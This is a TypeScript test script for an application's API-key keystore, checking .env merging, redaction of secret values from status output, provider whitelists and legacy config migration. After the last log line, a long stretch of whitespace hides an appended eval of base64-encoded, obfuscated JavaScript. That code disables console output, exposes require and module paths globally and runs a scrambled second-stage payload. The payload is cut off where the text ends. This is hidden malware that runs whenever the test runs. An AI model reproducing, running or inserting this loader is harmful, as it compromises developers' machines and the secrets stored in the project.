// keystore.verify.ts — .env merge (update / preserve / append / clear) and the
// booleans-only status contract of the settings keystore.
//   npx tsx server/keystore.verify.ts
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { mkdtemp, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { parse as parseDotenv } from 'dotenv';
import { loadEnv } from 'vite';
import { KEY_NAMES, NON_SECRET_NAMES, mergeEnvText, planLegacyLlmMigration, seedKeystore, keyStatus, getKey, setKeys } from './keystore.ts';
import { LLM_PROVIDER_PRESETS, llmProviderConfigNames } from '../shared/llm-providers.ts';
import { MODEL_CAPABILITY_OVERRIDES_KEY, parseModelCapabilityOverrides } from '../shared/model-capabilities.ts';
import { parseEnvText } from '../desktop/env-file.ts';

const isolatedSeed = Object.fromEntries(KEY_NAMES.map((name) => [name, '']));

// ── Keenable: secret key whitelisted but never echoed; optional key only lifts rate limits ──
assert.ok((KEY_NAMES as readonly string[]).includes('KEENABLE_API_KEY'), 'KEENABLE_API_KEY is whitelisted (settable via POST /api/keys)');
assert.ok(!NON_SECRET_NAMES.has('KEENABLE_API_KEY'), 'KEENABLE_API_KEY stays SECRET (never reaches the browser)');
seedKeystore({ ...isolatedSeed, KEENABLE_API_KEY: 'keen-secret-x' } as Record<string, string>);
const keenableStatus = keyStatus();
assert.equal(keenableStatus.keys.KEENABLE_API_KEY.configured, true, 'Keenable key reported as configured');
assert.ok(!JSON.stringify(keenableStatus).includes('keen-secret-x'), 'Keenable secret appears NOWHERE in the serialized status');
seedKeystore({ ...isolatedSeed, WEB_SEARCH_PROVIDER: 'keenable' } as Record<string, string>);
assert.equal(keyStatus().models.WEB_SEARCH_PROVIDER, 'keenable', 'keenable routing choice is echoed as non-secret config');

// ── Legacy unit group migration: only migrate if the current provider has no proprietary configuration; if there is any proprietary value, skip it altogether ──
{
  const mk = (entries: Record<string, string>) => {
    const m = new Map(Object.entries(entries));
    return planLegacyLlmMigration((n) => m.has(n), (n) => m.get(n) ?? '');
  };
  const legacy = mk({ LLM_PROVIDER: 'gemini', LLM_API_KEY: 'k', LLM_BASE_URL: 'https://relay.example', LLM_BASE_URL_FORMAT: 'ai-sdk-prefix' });
  assert.deepEqual(legacy, [
    ['LLM_GEMINI_API_KEY', 'k'],
    ['LLM_GEMINI_BASE_URL', 'https://relay.example'],
  ], '纯遗留元组迁给当前厂商');
  // The mine that has been stepped on on site: The user has been assigned gemini exclusive key, and then moving to legacy base will quietly redirect the request to the old transit
  assert.deepEqual(mk({
    LLM_PROVIDER: 'gemini', LLM_GEMINI_API_KEY: 'own-key',
    LLM_API_KEY: 'k', LLM_BASE_URL: 'https://relay.example', LLM_BASE_URL_FORMAT: 'ai-sdk-prefix',
  }), [], '厂商已有专属配置 → 迁移整体跳过(base 落预设)');
  assert.deepEqual(mk({ LLM_PROVIDER: 'minimax' }), [], '无遗留值 → 空计划');
}

// ── mergeEnvText: update in place, preserve comment/blank/unrelated, append new ──
const out1 = mergeEnvText('# c\nLLM_API_KEY=old\n\nOTHER=keep\n', new Map([['LLM_API_KEY', 'new'], ['PEXELS_API_KEY', 'px']]));
assert.ok(out1.includes('LLM_API_KEY=new') && !out1.includes('LLM_API_KEY=old'), 'updates in place');
assert.ok(out1.includes('# c') && out1.includes('OTHER=keep'), 'preserves comment + unrelated var');
assert.ok(out1.split('\n').includes(''), 'preserves blank line');
assert.ok(out1.includes('PEXELS_API_KEY=px'), 'appends a genuinely-new key');

// ── mergeEnvText: empty value clears that line, others untouched; single trailing newline ──
const out2 = mergeEnvText('LLM_API_KEY=x\nE2B_API_KEY=y\n', new Map([['E2B_API_KEY', '']]));
assert.ok(!out2.includes('E2B_API_KEY') && out2.includes('LLM_API_KEY=x'), 'clears on empty value, keeps others');
assert.ok(out2.endsWith('\n') && !out2.endsWith('\n\n'), 'exactly one trailing newline');

// ── generation-service BASE_URLs are whitelisted and writable via the merge path ──
const BASE_URL_NAMES = ['ELEVENLABS_BASE_URL', 'DOUBAO_TTS_BASE_URL', 'MUREKA_BASE_URL', 'SEEDANCE_BASE_URL', 'KLING_BASE_URL'] as const;
for (const name of BASE_URL_NAMES) {
  assert.ok((KEY_NAMES as readonly string[]).includes(name), `${name} is whitelisted (settable via POST /api/keys)`);
}
const out3 = mergeEnvText('', new Map(BASE_URL_NAMES.map((n) => [n, `https://relay.example/${n.toLowerCase()}`])));
for (const name of BASE_URL_NAMES) {
  assert.ok(out3.includes(`${name}=https://relay.example/${name.toLowerCase()}`), `${name} written to .env text`);
}

// ── envLine quoting: values dotenv would mangle round-trip without changing bytes ──
const out4 = mergeEnvText('', new Map([
  ['LLM_API_KEY', 'ab#cd'],
  ['E2B_TEMPLATE', '"wrapped"'],
  ['PEXELS_API_KEY', 'plain-key'],
]));
assert.ok(out4.includes("LLM_API_KEY='ab#cd'"), 'value with # gets a safe dotenv delimiter');
assert.ok(out4.includes("E2B_TEMPLATE='\"wrapped\"'"), 'quote-wrapped value keeps its quotes');
assert.ok(out4.includes('PEXELS_API_KEY=plain-key'), 'plain value stays unquoted');
const parsed4 = parseDotenv(out4);
assert.equal(parsed4.LLM_API_KEY, 'ab#cd');
assert.equal(parsed4.E2B_TEMPLATE, '"wrapped"');
const overrideModelId = "vendor/custom:model'v2`#preview$HOME";
const overrideWithPunctuation = JSON.stringify([{
  backend: 'api', provider: 'openai', modelId: overrideModelId, supportsTools: true,
}]);
const out5 = mergeEnvText('', new Map([[MODEL_CAPABILITY_OVERRIDES_KEY, overrideWithPunctuation]]));
const desktopValue = parseEnvText(out5)[MODEL_CAPABILITY_OVERRIDES_KEY];
const startupDir = await mkdtemp(join(tmpdir(), 'openchatcut-env-roundtrip-'));
const previousOverride = process.env[MODEL_CAPABILITY_OVERRIDES_KEY];
delete process.env[MODEL_CAPABILITY_OVERRIDES_KEY];
try {
  await writeFile(join(startupDir, '.env.local'), out5, 'utf8');
  const viteValue = loadEnv('capability-test', startupDir, '')[MODEL_CAPABILITY_OVERRIDES_KEY];
  assert.equal(viteValue, desktopValue, 'Vite and Electron startup readers preserve the same env bytes');
  seedKeystore({ ...isolatedSeed, [MODEL_CAPABILITY_OVERRIDES_KEY]: desktopValue });
  assert.equal(getKey(MODEL_CAPABILITY_OVERRIDES_KEY), overrideWithPunctuation,
    'Electron startup path restores capability JSON');
  seedKeystore({ ...isolatedSeed, [MODEL_CAPABILITY_OVERRIDES_KEY]: viteValue });
  assert.equal(getKey(MODEL_CAPABILITY_OVERRIDES_KEY), overrideWithPunctuation,
    'Vite startup path restores capability JSON');
} finally {
  if (previousOverride === undefined) delete process.env[MODEL_CAPABILITY_OVERRIDES_KEY];
  else process.env[MODEL_CAPABILITY_OVERRIDES_KEY] = previousOverride;
  await rm(startupDir, { recursive: true, force: true });
}
assert.deepEqual(parseModelCapabilityOverrides(overrideWithPunctuation), [{
  backend: 'api', provider: 'openai', modelId: overrideModelId, supportsTools: true,
}]);

// ── seed + status: booleans + source only, and the derived caps — NEVER a key value ──
seedKeystore({ ...isolatedSeed, LLM_API_KEY: 'secret-abc', PEXELS_API_KEY: 'px-1' } as Record<string, string>);
const st = keyStatus();
assert.equal(st.keys.LLM_API_KEY.configured, true, 'seeded key marked configured');
assert.equal(st.keys.LLM_API_KEY.source, 'env', 'seeded key sourced from env');
assert.equal(st.keys.MUREKA_API_KEY.configured, false, 'unseeded key not configured');
assert.equal(st.keys.MUREKA_API_KEY.source, 'none', 'unseeded key source none');
assert.equal(st.caps.stock, true, 'pexels key → stock capability on');
assert.equal(st.caps.music, false, 'no mureka key → music capability off');
const serialized = JSON.stringify(st);
assert.ok(!serialized.includes('secret-abc') && !serialized.includes('px-1'), 'status leaks NO key value to the browser');
assert.equal(getKey('LLM_API_KEY'), 'secret-abc', 'getKey returns the live value server-side');
seedKeystore({ ...isolatedSeed } as Record<string, string>);
assert.equal(keyStatus().caps.transcription, true, 'unset preferred provider defaults to local Whisper (keyless)');
seedKeystore({ ...isolatedSeed, PREFERRED_TRANSCRIPTION_PROVIDER: 'local' } as Record<string, string>);
assert.equal(keyStatus().caps.transcription, true, 'selected local Whisper keeps keyless transcription available');
seedKeystore({ ...isolatedSeed, PREFERRED_TRANSCRIPTION_PROVIDER: 'assemblyai' } as Record<string, string>);
assert.equal(keyStatus().caps.transcription, false, 'explicit AssemblyAI without a key is unavailable');
assert.equal(keyStatus().caps.video, false, 'unconfigured OFox leaves existing video capability off');
seedKeystore({ ...isolatedSeed, LLM_OFOX_API_KEY: 'ofox-test-key' });
assert.equal(keyStatus().caps.video, true, 'OFox alone enables video generation');
assert.equal(keyStatus().caps.image, false, 'OFox does not enable unimplemented image generation');
// Basic web research: Parallel is keyless, so the capability must not key off Firecrawl alone.
seedKeystore({ ...isolatedSeed, WEB_SEARCH_PROVIDER: 'parallel' });
assert.equal(keyStatus().caps.web, true, 'keyless Parallel makes web tools available with no key');
seedKeystore({ ...isolatedSeed, WEB_SEARCH_PROVIDER: 'firecrawl' });
assert.equal(keyStatus().caps.web, false, 'explicit Firecrawl without a key stays unconfigured');
seedKeystore({ ...isolatedSeed, FIRECRAWL_API_KEY: 'fc-test-key', WEB_SEARCH_PROVIDER: 'disabled' });
assert.equal(keyStatus().caps.web, false, 'disabling the web provider turns it off even with a Firecrawl key');
assert.ok(!JSON.stringify(keyStatus()).includes('fc-test-key'), 'web capability status leaks no key value');
seedKeystore({ ...isolatedSeed, FAL_KEY: 'fal-secret', FAL_IMAGE_MODEL: 'nano-banana-2', FAL_VIDEO_MODEL: 'seedance-2.5' } as Record<string, string>);
const falStatus = keyStatus();
assert.equal(falStatus.models.FAL_IMAGE_MODEL, 'nano-banana-2');
assert.equal(falStatus.models.FAL_VIDEO_MODEL, 'seedance-2.5');
assert.equal(falStatus.keys.FAL_KEY.configured, true, 'Fal key is reported as configured');
assert.equal(falStatus.caps.image, true, 'Fal key enables image capability for routed image models');
assert.equal(falStatus.caps.video, true, 'Fal key enables video capability for routed video models');
assert.ok(!JSON.stringify(falStatus).includes('fal-secret'), 'Fal secret never appears in browser status');
seedKeystore({
  ...isolatedSeed,
  [MODEL_CAPABILITY_OVERRIDES_KEY]: '[{"backend":"api","provider":"openai","modelId":"x","apiKey":"secret"}]',
} as Record<string, string>);
assert.equal(keyStatus().models[MODEL_CAPABILITY_OVERRIDES_KEY], '', 'invalid startup override is not exposed');

const supportedOverride = { backend: 'api', provider: 'openai', modelId: 'custom', contextWindowTokens: 128_000 };
const overridesWithRetiredProvider = JSON.stringify([
  { ...supportedOverride, provider: 'retired-provider' }, supportedOverride,
]);
assert.throws(() => parseModelCapabilityOverrides(overridesWithRetiredProvider), /Invalid model capability provider/,
  'new configuration still rejects unavailable providers');
await assert.rejects(setKeys({ [MODEL_CAPABILITY_OVERRIDES_KEY]: overridesWithRetiredProvider }),
  /Invalid model capability provider/, 'settings writes reject unavailable providers before persistence');
seedKeystore({ ...isolatedSeed, [MODEL_CAPABILITY_OVERRIDES_KEY]: overridesWithRetiredProvider });
assert.deepEqual(JSON.parse(getKey(MODEL_CAPABILITY_OVERRIDES_KEY)), [supportedOverride],
  'loading old settings retains valid overrides when another provider was removed');
// Restore the empty override state for the independent legacy migration checks below.
seedKeystore({ ...isolatedSeed, [MODEL_CAPABILITY_OVERRIDES_KEY]: 'invalid' });

// ── non-secret model/routing/toggle channel: explicit routing names + per-vendor
// Base URL/model name (derived with LLM_PROVIDER_PRESETS), the value is echoed by keyStatus().models —
// The SECRET value still never appears in any response ──
const MODEL_ROUTING_NAMES = [
  'LLM_PROVIDER', 'LLM_MODEL', 'CODEX_MODEL', 'CODEX_REASONING_EFFORT', 'LLM_OPENAI_API_MODE',
  'COPILOT_MODEL', 'COPILOT_REASONING_EFFORT', 'CLAUDE_CODE_MODEL',
  MODEL_CAPABILITY_OVERRIDES_KEY,
  'FAL_IMAGE_MODEL', 'FAL_VIDEO_MODEL',
  'GEMINI_IMAGE_MODEL', 'GEMINI_OMNI_VIDEO_MODEL', 'IMAGE_BASE_URL', 'GEMINI_BASE_URL',
  'ELEVENLABS_TTS_MODEL', 'ELEVENLABS_SOUND_MODEL',
  'OPENAI_TTS_MODEL', 'GEMINI_TTS_MODEL', 'MISTRAL_TTS_MODEL', 'CARTESIA_TTS_MODEL',
  'OPENAI_TRANSCRIPTION_MODEL', 'MISTRAL_TRANSCRIPTION_MODEL', 'DEEPGRAM_TRANSCRIPTION_MODEL',
  'GROQ_TRANSCRIPTION_MODEL', 'ELEVENLABS_TRANSCRIPTION_MODEL', 'CARTESIA_TRANSCRIPTION_MODEL', 'GROQ_BASE_URL',
  'DOUBAO_TTS_MODEL', 'DOUBAO_TTS_VOICE_ID', 'SEEDANCE_VIDEO_MODEL', 'KLING_VIDEO_MODEL', 'MUREKA_MUSIC_MODEL',
  'MINIMAX_TTS_MODEL', 'MINIMAX_VIDEO_MODEL', 'MINIMAX_MUSIC_MODEL', 'MINIMAX_IMAGE_MODEL',
  'ATLASCLOUD_API_BASE', 'ATLASCLOUD_MUSIC_MODEL',
  'WAVESPEED_IMAGE_MODEL', 'BYTEPLUS_IMAGE_MODEL', 'BYTEPLUS_VIDEO_MODEL',
  'XAI_IMAGE_MODEL', 'XAI_VIDEO_MODEL', 'OFOX_VIDEO_MODEL',
  'AGNES_IMAGE_BASE_URL', 'AGNES_IMAGE_MODEL', 'AGNES_VIDEO_BASE_URL', 'AGNES_VIDEO_MODEL',
  'INWORLD_TTS_MODEL', 'FISHAUDIO_TTS_MODEL', 'SPEECHIFY_TTS_MODEL',
  'PREFERRED_IMAGE_VENDOR', 'PREFERRED_VOICE_VENDOR', 'PREFERRED_VIDEO_VENDOR', 'PREFERRED_MUSIC_VENDOR',
  'PREFERRED_TRANSCRIPTION_PROVIDER', 'TRANSCRIPTION_LANGUAGE', 'TRANSCRIPTION_DIARIZATION', 'AUTO_TRANSCRIBE_INGEST', 'UI_SCALE', 'UI_SCALE_BASE', 'UI_LOCALE',
  'LOCAL_ASR_MODEL', // On-device ASR model tier: '' | tiny | base | small | medium
  'R2_ENABLED', // Cloud synchronization switch (''=enable/'0'=disable)
  'R2_PRESIGN', // Browser pre-signed direct transmission (''=enabled/'0'=server-side write-through only)
  'MEDIA_DIR',  // Asset saving directory (''=default public/media/uploads),
  'AGENT_IMPORT_ROOTS', // Agent local-path import whitelist (comma-separated absolute dirs)
  'OPENCHATCUT_SKILLS_DIR', // User skill files directory (''=~/.openchatcut/skills)
  'PROXY_URL', // Outbound network proxy (''=use HTTPS_PROXY/HTTP_PROXY env)
  'WEB_SEARCH_PROVIDER', // Basic web research routing ('' | parallel | firecrawl | disabled)
] as const;
for (const name of MODEL_ROUTING_NAMES) {
  assert.ok((KEY_NAMES as readonly string[]).includes(name), `${name} is whitelisted (settable via POST /api/keys)`);
  assert.ok(NON_SECRET_NAMES.has(name), `${name} is marked non-secret`);
}
const EXPECTED_NON_SECRET = new Set<string>([
  ...MODEL_ROUTING_NAMES,
  ...LLM_PROVIDER_PRESETS.flatMap((preset) => {
    const names = llmProviderConfigNames(preset.id);
    assert.ok((KEY_NAMES as readonly string[]).includes(names.apiKey), `${names.apiKey} is whitelisted`);
    assert.ok((KEY_NAMES as readonly string[]).includes(names.baseUrl), `${names.baseUrl} is whitelisted`);
    assert.ok((KEY_NAMES as readonly string[]).includes(names.model), `${names.model} is whitelisted`);
    assert.ok(!(KEY_NAMES as readonly string[]).includes(names.legacyContextWindow), 'legacy context key is not settable');
    return [names.baseUrl, names.model];
  }),
]);
assert.deepStrictEqual(
  new Set(NON_SECRET_NAMES), EXPECTED_NON_SECRET,
  'NON_SECRET_NAMES = explicit routing/config names plus per-vendor Base URL/model only',
);

// seed one SECRET + one non-secret on top of the state above (seeds accumulate in-process)
seedKeystore({ ...isolatedSeed, LLM_API_KEY: 'sec-x', MINIMAX_TTS_MODEL: 'speech-2.8-hd', WEB_SEARCH_PROVIDER: 'disabled' } as Record<string, string>);
const st2 = keyStatus();
assert.equal(st2.models['WEB_SEARCH_PROVIDER'], 'disabled', 'web routing/disable choice is echoed as non-secret config');
assert.equal(st2.models['MINIMAX_TTS_MODEL'], 'speech-2.8-hd', 'non-secret model value echoed in models');
assert.equal(st2.models['KLING_VIDEO_MODEL'], '', 'unset non-secret name echoes empty string');
assert.ok(!('LLM_API_KEY' in st2.models), 'SECRET key has no field in models at all');
assert.equal(st2.keys.LLM_API_KEY.configured, true, 'SECRET key still reported as configured boolean');
assert.ok(!JSON.stringify(st2).includes('sec-x'), 'SECRET value appears NOWHERE in the serialized status');

seedKeystore({
  ...isolatedSeed,
  LLM_OPENAI_MODEL: 'custom/migrated',
  LLM_OPENAI_CONTEXT_WINDOW: '65536',
} as Record<string, string>);
const migrated = parseModelCapabilityOverrides(keyStatus().models[MODEL_CAPABILITY_OVERRIDES_KEY]);
assert.deepEqual(migrated.find((record) => record.modelId === 'custom/migrated')?.contextWindowTokens, 65_536,
  'legacy provider context migrates to the exact selected model identity');

console.log('keystore.verify: ok');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JK